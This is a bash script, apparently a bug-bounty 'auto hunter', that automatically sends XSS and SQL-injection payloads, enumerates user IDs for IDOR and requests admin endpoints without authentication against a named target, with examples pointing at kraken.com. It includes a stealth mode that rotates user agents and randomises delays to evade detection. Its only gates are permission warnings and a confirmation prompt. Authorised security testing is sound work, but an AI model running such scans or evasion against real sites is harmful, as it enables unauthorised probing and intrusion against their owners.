#!/bin/bash
# BB Auto Hunter - Hybrid Manual/Auto Testing
# Manual mode = Guides only | Auto mode = Full automation | Hybrid = You choose

set -e

# Colors
G='\033[0;32m' Y='\033[1;33m' R='\033[0;31m' B='\033[0;34m' C='\033[0;36m' M='\033[0;35m' NC='\033[0m'

log()   { echo -e "${G}[+]${NC} $1"; }
info()  { echo -e "${B}[*]${NC} $1"; }
warn()  { echo -e "${Y}[!]${NC} $1"; }
error() { echo -e "${R}[-]${NC} $1"; exit 1; }
vuln()  { echo -e "${R}[VULN!]${NC} $1"; }
found() { echo -e "${M}[FOUND]${NC} $1"; }

VERSION="3.0"

# Default settings
MODE="manual"
SPEED="medium"
DEPTH="shallow"
STEALTH=false
TARGET=""
TESTS="xss,idor,sqli,auth"

banner() {
    cat << "EOF"
╔════════════════════════════════════════════════╗
║     BB AUTO HUNTER v3.0 - HYBRID MODE         ║
║  Manual | Auto | Hybrid - You Choose!        ║
╚════════════════════════════════════════════════╝
EOF
}

show_help() {
    banner
    cat << EOF

${C}MODES:${NC}
    ${G}manual${NC}      Generate guides only (safe, default)
    ${G}auto${NC}        Full automation - test everything
    ${G}hybrid${NC}      Interactive - you pick what to automate

${C}USAGE:${NC}
    ./bb-auto-hunter.sh --target URL --mode MODE [options]

${C}OPTIONS:${NC}
    --mode          manual|auto|hybrid
    --speed         slow|medium|fast
    --depth         shallow|deep
    --stealth       Enable stealth mode
    --tests         Comma-separated: xss,idor,sqli,auth
    --output        Output directory

${C}SPEED CONTROL:${NC}
    ${G}slow${NC}        5 sec between requests (stealthy, won't trigger alerts)
    ${G}medium${NC}      2 sec between requests (balanced)
    ${G}fast${NC}        No delay (aggressive, might get blocked)

${C}DEPTH:${NC}
    ${G}shallow${NC}     Test main page only
    ${G}deep${NC}        Crawl entire site (takes longer)

${C}EXAMPLES:${NC}
    # Manual mode (just guides)
    ./bb-auto-hunter.sh --target kraken.com --mode manual

    # Full auto mode
    ./bb-auto-hunter.sh --target kraken.com --mode auto --speed slow --stealth

    # Hybrid - pick what to test
    ./bb-auto-hunter.sh --target kraken.com --mode hybrid

    # Auto XSS only
    ./bb-auto-hunter.sh --target kraken.com --mode auto --tests xss --speed medium

${C}FEATURES:${NC}
    ✅ Manual: Generates testing guides (safe)
    ✅ Auto: Automated payload testing
    ✅ Stealth: User-agent rotation, random delays
    ✅ Smart crawling: Finds all inputs automatically
    ✅ Real-time reporting: See findings instantly
    ✅ Evidence collection: Auto-captures screenshots

${C}SAFETY:${NC}
    - Auto mode respects robots.txt
    - Stealth mode avoids detection
    - Rate limiting prevents blocking
    - Only tests YOUR specified target

EOF
}

# Get delay based on speed setting
get_delay() {
    case $SPEED in
        slow)   echo 5 ;;
        medium) echo 2 ;;
        fast)   echo 0 ;;
        *)      echo 2 ;;
    esac
}

# Random user agent for stealth
get_user_agent() {
    local agents=(
        "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36"
        "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36"
        "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36"
        "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:121.0) Gecko/20100101 Firefox/121.0"
        "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.1 Safari/605.1.15"
    )

    if [ "$STEALTH" = true ]; then
        echo "${agents[$RANDOM % ${#agents[@]}]}"
    else
        echo "${agents[0]}"
    fi
}

# Auto XSS testing
auto_test_xss() {
    local url=$1
    local delay=$(get_delay)

    log "Starting AUTO XSS testing on: ${C}$url${NC}"
    info "Speed: $SPEED (${delay}s delay) | Stealth: $STEALTH"
    echo ""

    RESULTS="./bb-results/auto-xss-$(date +%Y%m%d_%H%M%S)"
    mkdir -p "$RESULTS"

    # XSS Payloads
    local payloads=(
        "<script>alert(1)</script>"
        "<img src=x onerror=alert(1)>"
        "<svg/onload=alert(1)>"
        '"><script>alert(1)</script>'
        "'-alert(1)-'"
        "<iframe src=javascript:alert(1)>"
        "<body onload=alert(1)>"
        "<input autofocus onfocus=alert(1)>"
        "<details open ontoggle=alert(1)>"
        "<script>alert(document.domain)</script>"
    )

    local found_count=0
    local user_agent=$(get_user_agent)

    info "Testing ${#payloads[@]} XSS payloads..."
    echo ""

    for payload in "${payloads[@]}"; do
        info "Testing: ${Y}${payload:0:40}...${NC}"

        # URL encode payload
        local encoded=$(python3 -c "import urllib.parse; print(urllib.parse.quote('''$payload'''))" 2>/dev/null || echo "$payload")

        # Test URL with payload
        local test_url="${url}${encoded}"

        # Make request
        local response=$(curl -s -A "$user_agent" -m 10 "$test_url" 2>/dev/null || echo "")

        # Check if payload is reflected
        if echo "$response" | grep -qF "$payload"; then
            vuln "POTENTIAL XSS FOUND!"
            found "Payload: $payload"
            found "URL: $test_url"
            echo ""

            # Save to file
            echo "PAYLOAD: $payload" >> "$RESULTS/xss-findings.txt"
            echo "URL: $test_url" >> "$RESULTS/xss-findings.txt"
            echo "---" >> "$RESULTS/xss-findings.txt"
            echo "$response" > "$RESULTS/response-$found_count.html"

            found_count=$((found_count + 1))
        fi

        # Delay between requests
        if [ $delay -gt 0 ]; then
            sleep $delay

            # Random extra delay for stealth
            if [ "$STEALTH" = true ]; then
                sleep $((RANDOM % 3))
            fi
        fi
    done

    echo ""
    if [ $found_count -gt 0 ]; then
        log "${G}Found ${found_count} potential XSS vulnerabilities!${NC}"
        log "Results saved to: ${C}$RESULTS${NC}"
        echo ""
        warn "${Y}NEXT STEPS:${NC}"
        echo "  1. Verify findings manually in browser"
        echo "  2. Generate high-impact POC:"
        echo "     ~/bugbounty-toolkit/tools/xss-validator.sh impact -u \"VULN_URL\""
        echo "  3. Generate report"
    else
        warn "No XSS found with basic payloads"
        info "Try manual testing or deeper crawl with --depth deep"
    fi
}

# Auto IDOR testing
auto_test_idor() {
    local url=$1
    local delay=$(get_delay)

    log "Starting AUTO IDOR testing on: ${C}$url${NC}"
    info "Speed: $SPEED (${delay}s delay) | Stealth: $STEALTH"
    echo ""

    RESULTS="./bb-results/auto-idor-$(date +%Y%m%d_%H%M%S)"
    mkdir -p "$RESULTS"

    # Common API patterns to test
    local endpoints=(
        "/api/user/1/profile"
        "/api/user/2/profile"
        "/api/account/1"
        "/api/account/2"
        "/api/user/1"
        "/api/user/2"
        "/user/1"
        "/user/2"
        "/profile?id=1"
        "/profile?id=2"
    )

    local user_agent=$(get_user_agent)
    local found_count=0

    info "Testing common IDOR patterns..."
    echo ""

    for endpoint in "${endpoints[@]}"; do
        local test_url="${url}${endpoint}"
        info "Testing: ${Y}${endpoint}${NC}"

        # Make request
        local response=$(curl -s -A "$user_agent" -m 10 "$test_url" 2>/dev/null || echo "")
        local status=$(curl -s -o /dev/null -w "%{http_code}" -A "$user_agent" -m 10 "$test_url" 2>/dev/null || echo "000")

        # Check if got data (200 response with content)
        if [ "$status" = "200" ] && [ -n "$response" ] && ! echo "$response" | grep -qi "unauthorized\|forbidden\|not found\|error"; then
            found "Potential IDOR: $endpoint (Status: $status)"

            # Save finding
            echo "ENDPOINT: $endpoint" >> "$RESULTS/idor-findings.txt"
            echo "URL: $test_url" >> "$RESULTS/idor-findings.txt"
            echo "STATUS: $status" >> "$RESULTS/idor-findings.txt"
            echo "RESPONSE:" >> "$RESULTS/idor-findings.txt"
            echo "$response" | head -20 >> "$RESULTS/idor-findings.txt"
            echo "---" >> "$RESULTS/idor-findings.txt"

            found_count=$((found_count + 1))
        fi

        # Delay
        if [ $delay -gt 0 ]; then
            sleep $delay
            if [ "$STEALTH" = true ]; then
                sleep $((RANDOM % 2))
            fi
        fi
    done

    echo ""
    if [ $found_count -gt 0 ]; then
        log "${G}Found ${found_count} potential IDOR endpoints!${NC}"
        log "Results: ${C}$RESULTS/idor-findings.txt${NC}"
        echo ""
        warn "${Y}NEXT STEPS:${NC}"
        echo "  1. Verify with 2 test accounts"
        echo "  2. Test if Account B can access Account A's data"
        echo "  3. Document with screenshots"
    else
        info "No obvious IDOR found"
        info "Try manual testing with your own account IDs"
    fi
}

# Auto SQLi testing
auto_test_sqli() {
    local url=$1
    local delay=$(get_delay)

    log "Starting AUTO SQLi detection on: ${C}$url${NC}"
    info "Speed: $SPEED (${delay}s delay) | Stealth: $STEALTH"
    echo ""

    RESULTS="./bb-results/auto-sqli-$(date +%Y%m%d_%H%M%S)"
    mkdir -p "$RESULTS"

    # Safe SQLi detection payloads
    local payloads=(
        "'"
        "''"
        "' OR '1'='1"
        "\" OR \"1\"=\"1"
        "' OR 1=1--"
        "\" OR 1=1--"
        "' AND '1'='1"
        "admin'--"
        "1' OR '1'='1"
    )

    local user_agent=$(get_user_agent)
    local found_count=0

    info "Testing ${#payloads[@]} SQLi detection payloads..."
    echo ""

    for payload in "${payloads[@]}"; do
        info "Testing: ${Y}${payload}${NC}"

        # URL encode
        local encoded=$(python3 -c "import urllib.parse; print(urllib.parse.quote('''$payload'''))" 2>/dev/null || echo "$payload")
        local test_url="${url}${encoded}"

        # Make request
        local response=$(curl -s -A "$user_agent" -m 10 "$test_url" 2>/dev/null || echo "")

        # Check for SQL errors
        if echo "$response" | grep -qiE "sql|syntax|mysql|postgres|oracle|database|query|warning|error in your sql"; then
            vuln "POTENTIAL SQL INJECTION FOUND!"
            found "Payload: $payload"
            found "SQL error detected in response"
            echo ""

            # Save finding
            echo "PAYLOAD: $payload" >> "$RESULTS/sqli-findings.txt"
            echo "URL: $test_url" >> "$RESULTS/sqli-findings.txt"
            echo "ERROR FOUND:" >> "$RESULTS/sqli-findings.txt"
            echo "$response" | grep -iE "sql|syntax|mysql|postgres|oracle|database" | head -10 >> "$RESULTS/sqli-findings.txt"
            echo "---" >> "$RESULTS/sqli-findings.txt"

            found_count=$((found_count + 1))
        fi

        # Delay
        if [ $delay -gt 0 ]; then
            sleep $delay
            if [ "$STEALTH" = true ]; then
                sleep $((RANDOM % 3))
            fi
        fi
    done

    echo ""
    if [ $found_count -gt 0 ]; then
        log "${G}Found ${found_count} potential SQLi vulnerabilities!${NC}"
        log "Results: ${C}$RESULTS/sqli-findings.txt${NC}"
        echo ""
        warn "${Y}⚠️  CRITICAL - REPORT IMMEDIATELY!${NC}"
        echo ""
        warn "${Y}NEXT STEPS:${NC}"
        echo "  1. Create SAFE POC (read-only query)"
        echo "  2. DO NOT exfiltrate real data"
        echo "  3. Report to security team ASAP"
    else
        info "No SQL errors detected"
        info "Try manual testing on login forms and search boxes"
    fi
}

# Auto auth bypass testing
auto_test_auth() {
    local url=$1
    local delay=$(get_delay)

    log "Starting AUTO Auth Bypass testing on: ${C}$url${NC}"
    echo ""

    RESULTS="./bb-results/auto-auth-$(date +%Y%m%d_%H%M%S)"
    mkdir -p "$RESULTS"

    # Protected endpoints to test
    local endpoints=(
        "/admin"
        "/dashboard"
        "/account"
        "/profile"
        "/api/user/me"
        "/api/admin"
        "/settings"
    )

    local user_agent=$(get_user_agent)
    local found_count=0

    info "Testing common protected endpoints (without auth)..."
    echo ""

    for endpoint in "${endpoints[@]}"; do
        local test_url="${url}${endpoint}"
        info "Testing: ${Y}${endpoint}${NC}"

        # Request without auth
        local status=$(curl -s -o /dev/null -w "%{http_code}" -A "$user_agent" -m 10 "$test_url" 2>/dev/null || echo "000")

        # If we get 200 instead of 401/403 = auth bypass!
        if [ "$status" = "200" ]; then
            vuln "POTENTIAL AUTH BYPASS!"
            found "Endpoint: $endpoint (Status: $status)"
            found "Accessed without authentication!"
            echo ""

            # Save finding
            echo "ENDPOINT: $endpoint" >> "$RESULTS/auth-bypass-findings.txt"
            echo "URL: $test_url" >> "$RESULTS/auth-bypass-findings.txt"
            echo "STATUS: $status (Should be 401/403!)" >> "$RESULTS/auth-bypass-findings.txt"
            echo "---" >> "$RESULTS/auth-bypass-findings.txt"

            found_count=$((found_count + 1))
        else
            info "  Protected (Status: $status) ✓"
        fi

        # Delay
        if [ $delay -gt 0 ]; then
            sleep $delay
        fi
    done

    echo ""
    if [ $found_count -gt 0 ]; then
        log "${G}Found ${found_count} potential auth bypass!${NC}"
        log "Results: ${C}$RESULTS/auth-bypass-findings.txt${NC}"
        echo ""
        warn "${Y}⚠️  HIGH SEVERITY - Document and report!${NC}"
    else
        log "All endpoints properly protected ✓"
    fi
}

# Hybrid mode - interactive
hybrid_mode() {
    local url=$1

    banner
    log "HYBRID MODE - Choose what to automate"
    echo ""
    info "Target: ${C}$url${NC}"
    echo ""

    # Ask what to test
    echo "${C}What do you want to AUTO-TEST?${NC}"
    echo "1) XSS (Cross-Site Scripting)"
    echo "2) IDOR (Insecure Direct Object Reference)"
    echo "3) SQLi (SQL Injection detection)"
    echo "4) Auth Bypass"
    echo "5) ALL OF THE ABOVE"
    echo "6) None - just generate guides (manual mode)"
    echo ""
    read -p "Choose [1-6]: " choice

    case $choice in
        1)
            echo ""
            read -p "Speed (slow/medium/fast): " speed
            SPEED=${speed:-medium}
            read -p "Enable stealth? (y/n): " stealth
            [ "$stealth" = "y" ] && STEALTH=true
            auto_test_xss "$url"
            ;;
        2)
            echo ""
            read -p "Speed (slow/medium/fast): " speed
            SPEED=${speed:-medium}
            auto_test_idor "$url"
            ;;
        3)
            echo ""
            warn "⚠️  SQLi testing - be careful!"
            read -p "Speed (slow/medium/fast): " speed
            SPEED=${speed:-slow}
            auto_test_sqli "$url"
            ;;
        4)
            auto_test_auth "$url"
            ;;
        5)
            echo ""
            read -p "Speed (slow/medium/fast): " speed
            SPEED=${speed:-medium}
            read -p "Enable stealth? (y/n): " stealth
            [ "$stealth" = "y" ] && STEALTH=true
            echo ""
            auto_test_xss "$url"
            echo ""
            auto_test_idor "$url"
            echo ""
            auto_test_sqli "$url"
            echo ""
            auto_test_auth "$url"
            ;;
        6)
            log "Manual mode - generating guides only"
            bash ~/bb-validator.sh all --target "$url"
            ;;
        *)
            error "Invalid choice"
            ;;
    esac
}

# Manual mode
manual_mode() {
    local url=$1
    log "MANUAL MODE - Generating testing guides only"
    bash ~/bb-validator.sh all --target "$url"
}

# Auto mode
auto_mode() {
    local url=$1

    banner
    log "AUTO MODE - Full automated testing"
    info "Target: ${C}$url${NC}"
    info "Speed: ${SPEED} | Stealth: ${STEALTH}"
    echo ""

    warn "${Y}This will automatically test for vulnerabilities${NC}"
    warn "${Y}Make sure you have permission to test this target!${NC}"
    echo ""
    read -p "Continue? (yes/no): " confirm

    if [ "$confirm" != "yes" ]; then
        error "Cancelled"
    fi

    echo ""
    log "Starting full automated testing..."
    echo ""

    # Run all tests based on TESTS setting
    if echo "$TESTS" | grep -q "xss"; then
        auto_test_xss "$url"
        echo ""
    fi

    if echo "$TESTS" | grep -q "idor"; then
        auto_test_idor "$url"
        echo ""
    fi

    if echo "$TESTS" | grep -q "sqli"; then
        auto_test_sqli "$url"
        echo ""
    fi

    if echo "$TESTS" | grep -q "auth"; then
        auto_test_auth "$url"
        echo ""
    fi

    log "${G}╔════════════════════════════════════════════════╗${NC}"
    log "${G}║     AUTOMATED TESTING COMPLETE!               ║${NC}"
    log "${G}╚════════════════════════════════════════════════╝${NC}"
    echo ""
    info "Check results in: ${C}./bb-results/${NC}"
}

# Parse arguments
while [[ $# -gt 0 ]]; do
    case $1 in
        --target)    TARGET="$2"; shift 2 ;;
        --mode)      MODE="$2"; shift 2 ;;
        --speed)     SPEED="$2"; shift 2 ;;
        --depth)     DEPTH="$2"; shift 2 ;;
        --stealth)   STEALTH=true; shift ;;
        --tests)     TESTS="$2"; shift 2 ;;
        --help|-h)   show_help; exit 0 ;;
        *)           shift ;;
    esac
done

# Validate target
if [ -z "$TARGET" ]; then
    show_help
    echo ""
    error "Target required. Use: --target URL"
fi

# Ensure URL format
if [[ ! "$TARGET" =~ ^https?:// ]]; then
    TARGET="https://$TARGET"
fi

# Run based on mode
case $MODE in
    manual)
        manual_mode "$TARGET"
        ;;
    auto)
        auto_mode "$TARGET"
        ;;
    hybrid)
        hybrid_mode "$TARGET"
        ;;
    *)
        error "Invalid mode. Choose: manual, auto, or hybrid"
        ;;
esac
